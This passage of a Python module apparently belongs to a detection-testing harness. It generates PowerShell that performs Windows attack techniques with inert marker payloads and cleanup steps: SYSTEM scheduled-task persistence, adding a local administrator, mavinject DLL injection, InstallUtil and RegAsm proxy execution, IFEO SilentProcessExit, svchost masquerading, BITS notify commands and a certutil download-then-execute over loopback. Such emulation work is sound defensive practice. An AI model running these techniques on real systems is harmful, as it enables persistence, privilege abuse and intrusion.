        "$wmic = 'C:\\Windows\\System32\\wbem\\wmic.exe'\n"
        "if (-not (Test-Path $wmic)) { $wmic = 'wmic.exe' }\n"
        "$r.wmic = $wmic\n"
        # Win32_Process.Create needs an executable, not a .cmd -- wrap it in cmd.exe.
        # The whole command line must be ONE argument: a bare `/c` token is read by
        # wmic as an (invalid) verb switch.
        "$line = 'cmd.exe /c ' + $bat\n"
        "try { & $wmic process call create $line 2>&1 | Out-Null; "
        "$r.rc = $LASTEXITCODE; $r.executed = $true } "
        "catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 4\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'WMIC Win32_Process.Create ran the child' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _wmic_process_create_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "wmicproc.cmd"),
                                  _p(p["tag"], "wmicproc.marker")])(params)


def _task_name(tag: str) -> str:
    return f"logsim-{tag}"


def _schtasks_persist_execute(params):
    tag = params["tag"]
    name = _task_name(tag)
    bat, marker = _p(tag, "task.cmd"), _p(tag, "schtasks.marker")
    return (
        _h() +
        "$name = " + _q(name) + "\n"
        "$bat = " + _q(bat) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'schtasks_persist'; task = $name; bat = $bat }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $bat) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "$body = \"@echo off`r`necho schtasks-" + tag + ">\" + $marker + \"`r`n\"\n"
        "Set-Content -Path $bat -Value $body -Encoding ASCII\n"
        "& schtasks.exe /delete /tn $name /f 2>&1 | Out-Null\n"
        "try {\n"
        "  & schtasks.exe /create /tn $name /tr $bat /sc onlogon /ru SYSTEM /rl HIGHEST /f 2>&1 | Out-Null\n"
        "  $r.created = ($LASTEXITCODE -eq 0)\n"
        "} catch { $r.created = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.created) {\n"
        "  & schtasks.exe /run /tn $name 2>&1 | Out-Null\n"
        "  $r.ran = ($LASTEXITCODE -eq 0)\n"
        "}\n"
        "Start-Sleep -Seconds 6\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.created) { $r.result = 'scheduled task registered (onlogon, SYSTEM) and run' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _schtasks_persist_cleanup(params):
    tag = params["tag"]
    name = _task_name(tag)
    files = ",".join(_q(f) for f in (_p(tag, "task.cmd"), _p(tag, "schtasks.marker")))
    return (
        "& schtasks.exe /delete /tn " + _q(name) + " /f 2>&1 | Out-Null\n"
        "foreach ($p in @(" + files + ")) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "@{ removed = -not [bool](& schtasks.exe /query /tn " + _q(name) + " 2>&1 | Select-String 'logsim-') } "
        "| ConvertTo-Json -Compress\n"
    )


def _account_name(tag: str) -> str:
    return f"logsim{tag}"


def _local_account_add_execute(params):
    tag = params["tag"]
    user = _account_name(tag)
    pw = f"Lg!s{tag}9Q"
    return (
        _h() +
        "$user = " + _q(user) + "\n"
        "$pw = " + _q(pw) + "\n"
        "$r = [ordered]@{ technique = 'local_account_add'; user = $user }\n"
        "& net.exe user $user /delete 2>&1 | Out-Null\n"
        "try {\n"
        "  & net.exe user $user $pw /add 2>&1 | Out-Null\n"
        "  $r.created = ($LASTEXITCODE -eq 0)\n"
        "} catch { $r.created = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.created) {\n"
        "  & net.exe localgroup administrators $user /add 2>&1 | Out-Null\n"
        "  $r.admin_added = ($LASTEXITCODE -eq 0)\n"
        "}\n"
        "if ($r.created) { $r.result = 'local user created and added to Administrators' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _local_account_add_cleanup(params):
    user = _account_name(params["tag"])
    return (
        "$user = " + _q(user) + "\n"
        "& net.exe localgroup administrators $user /delete 2>&1 | Out-Null\n"
        "& net.exe user $user /delete 2>&1 | Out-Null\n"
        "& net.exe user $user 2>&1 | Out-Null\n"
        "@{ removed = ($LASTEXITCODE -ne 0) } | ConvertTo-Json -Compress\n"
    )


def _mavinject_inject_execute(params):
    tag = params["tag"]
    pidfile = _p(tag, "mavinject.pid")
    return (
        _h() +
        "$r = [ordered]@{ technique = 'mavinject_inject' }\n"
        "$mv = 'C:\\Windows\\System32\\mavinject.exe'\n"
        "$dll = 'C:\\Windows\\System32\\version.dll'\n"
        "$r.mavinject_present = Test-Path $mv\n"
        "if (-not $r.mavinject_present) { $r.exec_error = 'mavinject.exe not present'; "
        "$r | ConvertTo-Json -Compress; return }\n"
        "try {\n"
        "  $np = Start-Process -FilePath 'notepad.exe' -PassThru -WindowStyle Hidden -ErrorAction Stop\n"
        "  Set-Content -Path " + _q(pidfile) + " -Value $np.Id -Encoding ASCII\n"
        "  Start-Sleep -Seconds 2\n"
        "  $r.target_pid = $np.Id\n"
        "  & $mv ([string]$np.Id) /INJECTRUNNING $dll 2>&1 | Out-Null\n"
        "  $r.rc = $LASTEXITCODE\n"
        "  $r.injected = ($r.rc -eq 0)\n"
        "  $r.process_alive = -not $np.HasExited\n"
        "  try { Stop-Process -Id $np.Id -Force -ErrorAction SilentlyContinue } catch {}\n"
        "} catch { $r.injected = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.injected) { $r.result = 'Mavinject injected version.dll into notepad' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _mavinject_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "mavinject.pid")])(params)


_INSTALLUTIL_CS = """
using System;
using System.Collections;
using System.ComponentModel;
using System.Configuration.Install;
[RunInstaller(true)]
public class LogSimInstaller : Installer {
  public override void Install(IDictionary state) {
    System.IO.File.WriteAllText(@"__MARKER__", "installutil-__TAG__");
    base.Install(state);
  }
  public override void Uninstall(IDictionary state) { base.Uninstall(state); }
}
"""


def _installutil_proxy_execute(params):
    tag = params["tag"]
    src, dll, marker = (_p(tag, "installutil.cs"), _p(tag, "installutil.dll"),
                        _p(tag, "installutil.marker"))
    source = _INSTALLUTIL_CS.replace("__MARKER__", marker).replace("__TAG__", tag)
    return (
        _h() +
        "$src = " + _q(src) + "\n"
        "$dll = " + _q(dll) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'installutil_proxy'; source = $src; dll = $dll }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $src) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "Set-Content -Path $src -Value " + _q(source) + " -Encoding ASCII\n"
        "$fw = 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319'\n"
        "if (-not (Test-Path (Join-Path $fw 'csc.exe'))) { $fw = 'C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319' }\n"
        "$csc = Join-Path $fw 'csc.exe'\n"
        "$iu = Join-Path $fw 'InstallUtil.exe'\n"
        "$r.compiler = $csc\n"
        "if ((Test-Path $csc) -and (Test-Path $iu)) {\n"
        "  try {\n"
        "    $sci = Join-Path $fw 'System.Configuration.Install.dll'\n"
        # A RunInstaller class is a library: /target:exe needs a Main and fails CS5001.
        "    $cout = & $csc /nologo /target:library ('/out:' + $dll) ('/r:' + $sci) $src 2>&1 | Out-String\n"
        "    $r.compiled = ((Test-Path $dll) -and ($LASTEXITCODE -eq 0))\n"
        "    if (-not $r.compiled) { $r.compile_error = ($cout -replace \"`r?`n\", ' ').Trim() }\n"
        "  } catch { $r.compiled = $false; $r.exec_error = $_.Exception.Message }\n"
        "  if ($r.compiled) {\n"
        "    try { & $iu /logfile= /LogToConsole=false $dll 2>&1 | Out-Null; "
        "$r.installutil_rc = $LASTEXITCODE; $r.executed = $true } "
        "catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "  }\n"
        "} else { $r.compiled = $false; $r.exec_error = 'csc.exe/InstallUtil.exe not found under .NET Framework v4' }\n"
        "Start-Sleep -Seconds 2\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'InstallUtil ran the assembly Install method' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _installutil_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "installutil.cs"),
                                  _p(p["tag"], "installutil.dll"),
                                  _p(p["tag"], "installutil.pdb"),
                                  # InstallUtil writes <assembly>.InstallState next to the DLL.
                                  _p(p["tag"], "installutil.InstallState"),
                                  _p(p["tag"], "installutil.marker")])(params)


_REGASM_CS = """
using System;
using System.Runtime.InteropServices;
[ComVisible(true)]
[Guid("__GUID__")]
[ProgId("LogSim.__TAG__")]
[ClassInterface(ClassInterfaceType.None)]
public class LogSimCom {
  [ComRegisterFunction]
  public static void Register(Type t) {
    System.IO.File.WriteAllText(@"__MARKER__", "regasm-__TAG__");
  }
  [ComUnregisterFunction]
  public static void Unregister(Type t) { }
}
"""


def _regasm_proxy_execute(params):
    tag = params["tag"]
    guid = _guid(tag, "regasm")
    src, dll, marker = (_p(tag, "regasm.cs"), _p(tag, "regasm.dll"),
                        _p(tag, "regasm.marker"))
    source = (_REGASM_CS.replace("__MARKER__", marker).replace("__TAG__", tag)
              # [Guid] takes the brace-less "D" form; csc rejects {…} with CS0647.
              .replace("__GUID__", guid.strip("{}")))
    return (
        _h() +
        "$src = " + _q(src) + "\n"
        "$dll = " + _q(dll) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$guid = " + _q(guid) + "\n"
        "$r = [ordered]@{ technique = 'regasm_proxy'; source = $src; dll = $dll; clsid = $guid }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $src) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "Set-Content -Path $src -Value " + _q(source) + " -Encoding ASCII\n"
        "$fw = 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319'\n"
        "if (-not (Test-Path (Join-Path $fw 'csc.exe'))) { $fw = 'C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319' }\n"
        "$csc = Join-Path $fw 'csc.exe'\n"
        "$regasm = Join-Path $fw 'RegAsm.exe'\n"
        "$r.tool = $regasm\n"
        "if ((Test-Path $csc) -and (Test-Path $regasm)) {\n"
        "  try {\n"
        "    & $csc /nologo /target:library ('/out:' + $dll) $src 2>&1 | Out-Null\n"
        "    $r.compiled = ((Test-Path $dll) -and ($LASTEXITCODE -eq 0))\n"
        "  } catch { $r.compiled = $false; $r.exec_error = $_.Exception.Message }\n"
        "  if ($r.compiled) {\n"
        "    try { & $regasm /nologo $dll 2>&1 | Out-Null; "
        "$r.regasm_rc = $LASTEXITCODE; $r.executed = $true } "
        "catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "  }\n"
        "} else { $r.compiled = $false; $r.exec_error = 'csc.exe/RegAsm.exe not found under .NET Framework v4' }\n"
        "Start-Sleep -Seconds 2\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'RegAsm invoked the ComRegisterFunction' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _regasm_cleanup(params):
    tag = params["tag"]
    guid = _guid(tag, "regasm")
    keys = [("Registry::HKEY_CLASSES_ROOT\\CLSID\\" + guid),
            ("Registry::HKEY_CLASSES_ROOT\\LogSim." + tag)]
    files = [_p(tag, "regasm.cs"), _p(tag, "regasm.dll"), _p(tag, "regasm.marker")]
    return (
        "$dll = " + _q(_p(tag, "regasm.dll")) + "\n"
        "$fw = 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319'\n"
        "if (-not (Test-Path (Join-Path $fw 'RegAsm.exe'))) { $fw = 'C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319' }\n"
        "$regasm = Join-Path $fw 'RegAsm.exe'\n"
        "if ((Test-Path $dll) -and (Test-Path $regasm)) { & $regasm /u $dll 2>&1 | Out-Null }\n"
        "foreach ($k in @(" + ",".join(_q(k) for k in keys) + ")) { if (Test-Path $k) { "
        "Remove-Item -Path $k -Recurse -Force -ErrorAction SilentlyContinue } }\n"
        "foreach ($p in @(" + ",".join(_q(f) for f in files) + ")) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "@{ removed = $true } | ConvertTo-Json -Compress\n"
    )


def _silent_process_exit_execute(params):
    tag = params["tag"]
    key = _ifeo_key("notepad.exe")
    sub = key + "\\SilentProcessExit"
    bat, marker = _p(tag, "silentexit.cmd"), _p(tag, "silentexit.marker")
    prev = _p(tag, "silentexit.prev")
    return (
        _h() +
        "$key = " + _q(key) + "\n"
        "$sub = " + _q(sub) + "\n"
        "$bat = " + _q(bat) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$prevfile = " + _q(prev) + "\n"
        "$r = [ordered]@{ technique = 'silent_process_exit'; key = $sub }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $bat) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "$body = \"@echo off`r`necho silentexit-" + tag + ">\" + $marker + \"`r`n\"\n"
        "Set-Content -Path $bat -Value $body -Encoding ASCII\n"
        "try {\n"
        "  $old = (Get-ItemProperty -Path $key -Name GlobalFlag -ErrorAction SilentlyContinue).GlobalFlag\n"
        "  if ($null -ne $old) { Set-Content -Path $prevfile -Value $old -Encoding ASCII }\n"
        "  New-Item -Path $sub -Force | Out-Null\n"
        "  Set-ItemProperty -Path $sub -Name MonitorProcess -Value ('\"C:\\Windows\\System32\\cmd.exe\" /c \"' + $bat + '\"')\n"
        "  Set-ItemProperty -Path $sub -Name ReportingMode -Value 0 -Type DWord\n"
        "  Set-ItemProperty -Path $key -Name GlobalFlag -Value 0x200 -Type DWord\n"
        "  $r.key_set = $true\n"
        "} catch { $r.key_set = $false; $r.exec_error = $_.Exception.Message }\n"
        # The analytic is the key write. On this Win10 19045 build the kernel does not
        # raise the silent-exit notification even for a process that exits on its own,
        # so the monitor launch is reported as configured, not as executed.
        "if ($r.key_set) {\n"
        "  $np = Start-Process -FilePath 'notepad.exe' -PassThru -WindowStyle Hidden -ErrorAction SilentlyContinue\n"
        "  Start-Sleep -Seconds 3\n"
        "  if ($np -and -not $np.HasExited) { Stop-Process -Id $np.Id -Force -ErrorAction SilentlyContinue }\n"
        "}\n"
        "Start-Sleep -Seconds 5\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'SilentProcessExit monitor ran on process exit' }\n"
        "elseif ($r.key_set) { $r.result = 'SilentProcessExit MonitorProcess + GlobalFlag configured (monitor did not launch)' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _silent_process_exit_cleanup(params):
    tag = params["tag"]
    key = _ifeo_key("notepad.exe")
    sub = key + "\\SilentProcessExit"
    prev = _p(tag, "silentexit.prev")
    files = ",".join(_q(f) for f in (_p(tag, "silentexit.cmd"),
                                     _p(tag, "silentexit.marker")))
    return (
        "$key = " + _q(key) + "\n"
        "$sub = " + _q(sub) + "\n"
        "$prevfile = " + _q(prev) + "\n"
        "if (Test-Path $sub) { Remove-Item -Path $sub -Recurse -Force -ErrorAction SilentlyContinue }\n"
        "if (Test-Path $key) {\n"
        "  if (Test-Path $prevfile) {\n"
        "    $v = [int](Get-Content $prevfile -ErrorAction SilentlyContinue)\n"
        "    Set-ItemProperty -Path $key -Name GlobalFlag -Value $v -Type DWord\n"
        "  } else { Remove-ItemProperty -Path $key -Name GlobalFlag -ErrorAction SilentlyContinue }\n"
        "  $names = @((Get-Item $key).GetValueNames())\n"
        "  $subs = @(Get-ChildItem $key -ErrorAction SilentlyContinue)\n"
        "  if ($names.Count -eq 0 -and $subs.Count -eq 0) { Remove-Item -Path $key -Force -ErrorAction SilentlyContinue }\n"
        "}\n"
        "foreach ($p in @(" + files + "," + _q(prev) + ")) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "@{ removed = $true } | ConvertTo-Json -Compress\n"
    )


def _masquerade_copy_execute(params):
    tag = params["tag"]
    exe, bat, marker = (_p(tag, "svchost.exe"), _p(tag, "masquerade.cmd"),
                        _p(tag, "masquerade.marker"))
    return (
        _h() +
        "$exe = " + _q(exe) + "\n"
        "$bat = " + _q(bat) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'masquerade_copy'; exe = $exe }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $exe) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "$body = \"@echo off`r`necho masquerade-" + tag + ">\" + $marker + \"`r`n\"\n"
        "Set-Content -Path $bat -Value $body -Encoding ASCII\n"
        "try { Copy-Item -Path 'C:\\Windows\\System32\\cmd.exe' -Destination $exe -Force -ErrorAction Stop; "
        "$r.copied = (Test-Path $exe) } catch { $r.copied = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.copied) {\n"
        "  try { & $exe /c $bat 2>&1 | Out-Null; $r.rc = $LASTEXITCODE; $r.executed = $true } "
        "catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "}\n"
        "Start-Sleep -Seconds 2\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'cmd.exe copy named svchost.exe ran the child' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _masquerade_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "svchost.exe"),
                                  _p(p["tag"], "masquerade.cmd"),
                                  _p(p["tag"], "masquerade.marker")])(params)


def _bits_job_execute(params):
    tag = params["tag"]
    job = f"logsim-{tag}"
    bat, marker = _p(tag, "bits.cmd"), _p(tag, "bits.marker")
    dst = _p(tag, "bits-dst.txt")
    return (
        _h() +
        "$job = " + _q(job) + "\n"
        "$bat = " + _q(bat) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$dst = " + _q(dst) + "\n"
        "$r = [ordered]@{ technique = 'bits_job'; job = $job }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $bat) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "$body = \"@echo off`r`necho bits-" + tag + ">\" + $marker + \"`r`n\"\n"
        "Set-Content -Path $bat -Value $body -Encoding ASCII\n"
        "& bitsadmin.exe /cancel $job 2>&1 | Out-Null\n"
        "try {\n"
        "  & bitsadmin.exe /create $job 2>&1 | Out-Null\n"
        "  $r.created = ($LASTEXITCODE -eq 0)\n"
        "  if ($r.created) {\n"
        "    & bitsadmin.exe /addfile $job 'http://127.0.0.1:1/logsim.txt' $dst 2>&1 | Out-Null\n"
        "    & bitsadmin.exe /setnotifycmdline $job 'cmd.exe' ('/c ' + $bat) 2>&1 | Out-Null\n"
        "    $r.notify_set = ($LASTEXITCODE -eq 0)\n"
        "    & bitsadmin.exe /resume $job 2>&1 | Out-Null\n"
        "    Start-Sleep -Seconds 8\n"
        "    & bitsadmin.exe /complete $job 2>&1 | Out-Null\n"
        "  }\n"
        "} catch { $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 3\n"
        "$r.marker_created = Test-Path $marker\n"
        "& bitsadmin.exe /cancel $job 2>&1 | Out-Null\n"
        "if ($r.created) { $r.result = 'BITS job created with a notify command, then cancelled' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _bits_cleanup(params):
    tag = params["tag"]
    return (
        "& bitsadmin.exe /cancel " + _q(f"logsim-{tag}") + " 2>&1 | Out-Null\n"
        + _rm_cleanup(lambda p: [_p(p["tag"], "bits.cmd"),
                                 _p(p["tag"], "bits.marker"),
                                 _p(p["tag"], "bits-dst.txt")])(params)
    )


# The canonical EICAR test string: every AV/file-reputation engine flags it and it is
# inert by design. Written, never executed -- the write is what the agent evaluates.
EICAR_TEST_STRING = (
    r"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
)


def _eicar_drop_execute(params):
    tag = params["tag"]
    f = _p(tag, "eicar.com")
    return (
        _h() +
        "$f = " + _q(f) + "\n"
        "$eicar = " + _q(EICAR_TEST_STRING) + "\n"
        "$r = [ordered]@{ technique = 'eicar_drop'; file = $f }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $f) | Out-Null\n"
        # One EICAR carrier at a time: clear earlier runs' files first.
        "Get-ChildItem -Path (Split-Path $f) -Filter 'logsim-*-eicar.com' -ErrorAction SilentlyContinue | "
        "Remove-Item -Force -ErrorAction SilentlyContinue\n"
        "try { [IO.File]::WriteAllText($f, $eicar); $r.written = $true } "
        "catch { $r.written = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 5\n"
        "$r.present = Test-Path $f\n"
        "if ($r.present) {\n"
        "  $r.bytes = (Get-Item $f).Length\n"
        "  try { $r.sha256 = (Get-FileHash -Path $f -Algorithm SHA256).Hash.ToLower() } catch {}\n"
        "}\n"
        "if ($r.present) { $r.result = 'EICAR test file on disk (inert; left for agent analysis)' }\n"
        "else { $r.result = 'EICAR test file was removed on write (agent/AV quarantine)' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _eicar_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "eicar.com")])(params)


def _urlcache_paths(tag: str):
    return (DROP_DIR + "\\" + f"logsim-{tag}-urlcache.cmd",
            DROP_DIR + "\\" + f"logsim-{tag}-urlcache.marker")


def _certutil_urlcache_execute(params):
    tag = params["tag"]
    out, marker = _urlcache_paths(tag)
    body = (
        "@echo off\r\n"
        f"echo logsim-urlcache-{tag}>\"{marker}\"\r\n"
        "exit /b 0\r\n"
    )
    return (
        _h() +
        "$dir = " + _q(DROP_DIR) + "\n"
        "$out = " + _q(out) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$tag = " + _q(tag) + "\n"
        "$body = " + _q(body) + "\n"
        "$r = [ordered]@{ technique = 'certutil_urlcache'; path = $out; out = $out; "
        "marker = $marker; local = $true }\n"
        "New-Item -ItemType Directory -Force -Path $dir | Out-Null\n"
        "foreach ($p in @($out, $marker)) { if (Test-Path $p) { Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "$bytes = [Text.Encoding]::ASCII.GetBytes($body)\n"
        "$expectedHash = ''\n"
        "$sha = [System.Security.Cryptography.SHA256]::Create()\n"
        "try { $expectedHash = (($sha.ComputeHash($bytes) | ForEach-Object { $_.ToString('x2') }) -join '') } "
        "finally { $sha.Dispose() }\n"
        "$r.expected_sha256 = $expectedHash\n"
        "$r.bytes_expected = $bytes.Length\n"
        "$listener = $null\n"
        "$p = $null\n"
        "$served = 0\n"
        "$r.started = $false\n"
        "$r.downloaded = $false\n"
        "$r.hash_match = $false\n"
        "try {\n"
        "  $listener = New-Object System.Net.Sockets.TcpListener([System.Net.IPAddress]::Loopback, 0)\n"
        "  $listener.Start()\n"
        "  $port = ([System.Net.IPEndPoint]$listener.LocalEndpoint).Port\n"
        "  $url = 'http://127.0.0.1:' + $port + '/logsim-' + $tag + '.cmd'\n"
        "  $r.url = $url; $r.port = $port; $r.host = '127.0.0.1'\n"
        "  $p = Start-Process -FilePath 'certutil.exe' -ArgumentList '-urlcache','-f',$url,$out "
        "-PassThru -WindowStyle Hidden -ErrorAction Stop\n"
        "  $r.started = $true\n"
        "  $deadline = (Get-Date).AddSeconds(15)\n"
        "  $accept = $listener.AcceptTcpClientAsync()\n"
        "  while ((Get-Date) -lt $deadline) {\n"
        "    if ($served -ge 2 -and $p.HasExited) { break }\n"
        "    $left = ($deadline - (Get-Date)).TotalMilliseconds\n"
        "    if ($left -le 0) { break }\n"
        "    $waitMs = [int][Math]::Min(500, [Math]::Max(50, $left))\n"
        "    if (-not $accept.Wait($waitMs)) {\n"
        "      if ($p.HasExited -and $served -ge 1) { break }\n"
        "      continue\n"
        "    }\n"
        "    $client = $accept.Result\n"
        "    try {\n"
        "      $stream = $client.GetStream()\n"
        "      $stream.ReadTimeout = 3000\n"
        "      $req = ''\n"
        "      $buf = New-Object byte[] 4096\n"
        "      while ($req -notmatch \"`r`n`r`n\" -and $req.Length -lt 8192) {\n"
        "        $n = $stream.Read($buf, 0, $buf.Length)\n"
        "        if ($n -le 0) { break }\n"
        "        $req += [Text.Encoding]::ASCII.GetString($buf, 0, $n)\n"
        "      }\n"
        "      $hdr = \"HTTP/1.0 200 OK`r`nContent-Type: application/octet-stream`r`n\" + "
        "\"Content-Length: $($bytes.Length)`r`nConnection: close`r`n`r`n\"\n"
        "      $hb = [Text.Encoding]::ASCII.GetBytes($hdr)\n"
        "      $stream.Write($hb, 0, $hb.Length)\n"
        "      $stream.Write($bytes, 0, $bytes.Length)\n"
        "      $stream.Flush()\n"
        "    } catch {} finally { try { $client.Close() } catch {} }\n"
        "    $served++\n"
        "    if (-not ($served -ge 2 -and $p.HasExited)) { $accept = $listener.AcceptTcpClientAsync() }\n"
        "  }\n"
        "  $r.served = $served\n"
        "  if (-not $p.HasExited) {\n"
        "    try { Wait-Process -Id $p.Id -Timeout 8 -ErrorAction Stop } "
        "catch { try { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue } catch {} }\n"
        "  }\n"
        "  if ($p.HasExited) { try { $r.certutil_rc = $p.ExitCode } catch {} }\n"
        "} catch { $r.exec_error = $_.Exception.Message }\n"
        "finally { if ($listener) { try { $listener.Stop() } catch {} } }\n"
        "$r.downloaded = Test-Path $out\n"
        "if ($r.downloaded) {\n"
        "  try {\n"
        "    $r.bytes = (Get-Item -LiteralPath $out).Length\n"
        "    $actual = (Get-FileHash -Path $out -Algorithm SHA256).Hash.ToLower()\n"
        "    $r.sha256 = $actual\n"
        "    $r.hash_match = ($actual -eq $expectedHash)\n"
        "  } catch { $r.hash_error = $_.Exception.Message }\n"
        "}\n"
        "if ($r.downloaded -and $r.hash_match) { "
        "$r.result = 'certutil -urlcache -f downloaded the loopback payload; sha256 matched' }\n"
        "elseif ($r.downloaded) { $r.result = 'certutil -urlcache -f wrote the file but sha256 did not match' }\n"
        "elseif ($r.started) { $r.result = 'certutil -urlcache -f ran but no file was written' }\n"
        "$r | ConvertTo-Json -Depth 8 -Compress\n"
    )


def _urlcache_judge(rc, out):
    if not out:
        return False, f"no result from payload (rc={rc})"
    if out.get("downloaded") and out.get("hash_match"):
        return True, (f"certutil downloaded {out.get('url')} from loopback "
                      f"({out.get('bytes')} bytes, sha256={str(out.get('sha256'))[:16]}...)")
    if out.get("downloaded"):
        return True, "certutil downloaded the loopback file (hash mismatch reported)"
    if out.get("exec_error"):
        return True, f"certutil urlcache attempted - blocked/failed ({str(out['exec_error'])[:100]})"
    return True, f"certutil urlcache attempted: {out.get('result') or 'no file written'}"


def _urlcache_cleanup(params):
    tag = params["tag"]
    out, marker = _urlcache_paths(tag)
    legacy = DROP_DIR + "\\" + f"logsim-{tag}-urlcache.txt"
    paths = ",".join(_q(p) for p in (out, legacy, marker))
    return (
        "foreach ($p in @(" + paths + ")) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "$remain = @(" + paths + " | Where-Object { Test-Path $_ })\n"
        "@{ removed = ($remain.Count -eq 0); path = " + _q(out) + " } | ConvertTo-Json -Compress\n"
    )


def _staged_exec_paths(tag: str):
    return DROP_DIR + "\\" + f"logsim-{tag}-staged-exec.marker"


def _staged_exec_execute(params):
    tag = params["tag"]
    marker_default = _staged_exec_paths(tag)
    marker = params.get("marker") or marker_default
    src = params.get("path", "")
    expected = params.get("sha256", "") or ""
    return (
        _h() +
        "$src = [string](" + _q(src) + ")\n"
        "$expected = [string](" + _q(expected) + ")\n"
        "$marker = [string](" + _q(marker) + ")\n"
        "if ([string]::IsNullOrWhiteSpace($marker)) { $marker = " + _q(marker_default) + " }\n"
        "$r = [ordered]@{ technique = 'staged_exec'; path = $src; marker = $marker }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $marker) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "$r.source_exists = (-not [string]::IsNullOrWhiteSpace($src)) -and "
        "(Test-Path -LiteralPath $src -PathType Leaf)\n"
        "if (-not $r.source_exists) {\n"
        "  $r.executed = $false; $r.hash_match = $false; $r.marker_created = $false\n"
        "  $r.exec_error = 'staged file not found: ' + $src\n"
        "  $r.result = 'handoff file not found'\n"
        "  $r | ConvertTo-Json -Depth 8 -Compress\n"
        "  return\n"
        "}\n"
        "try {\n"
        "  $r.file_name = Split-Path -Leaf $src\n"
        "  $r.bytes = (Get-Item -LiteralPath $src).Length\n"
        "  $r.sha256 = (Get-FileHash -Path $src -Algorithm SHA256).Hash.ToLower()\n"
        "  $r.expected_sha256 = $expected.ToLower()\n"
        "  $r.hash_match = (-not [string]::IsNullOrWhiteSpace($expected)) -and "
        "($r.sha256 -eq $expected.ToLower())\n"
        "} catch { $r.hash_match = $false; $r.exec_error = $_.Exception.Message }\n"
        "if (-not $r.hash_match) {\n"
        "  $r.executed = $false; $r.marker_created = $false\n"
        "  if (-not $r.exec_error) {\n"
        "    if ([string]::IsNullOrWhiteSpace($expected)) "
        "{ $r.exec_error = 'handoff sha256 was not supplied' }\n"
        "    else { $r.exec_error = 'handoff sha256 mismatch' }\n"
        "  }\n"
        "  $r.result = 'handoff file sha256 missing or did not match; not executed'\n"
        "  $r | ConvertTo-Json -Depth 8 -Compress\n"
        "  return\n"
        "}\n"
        "$r.executed = $false\n"
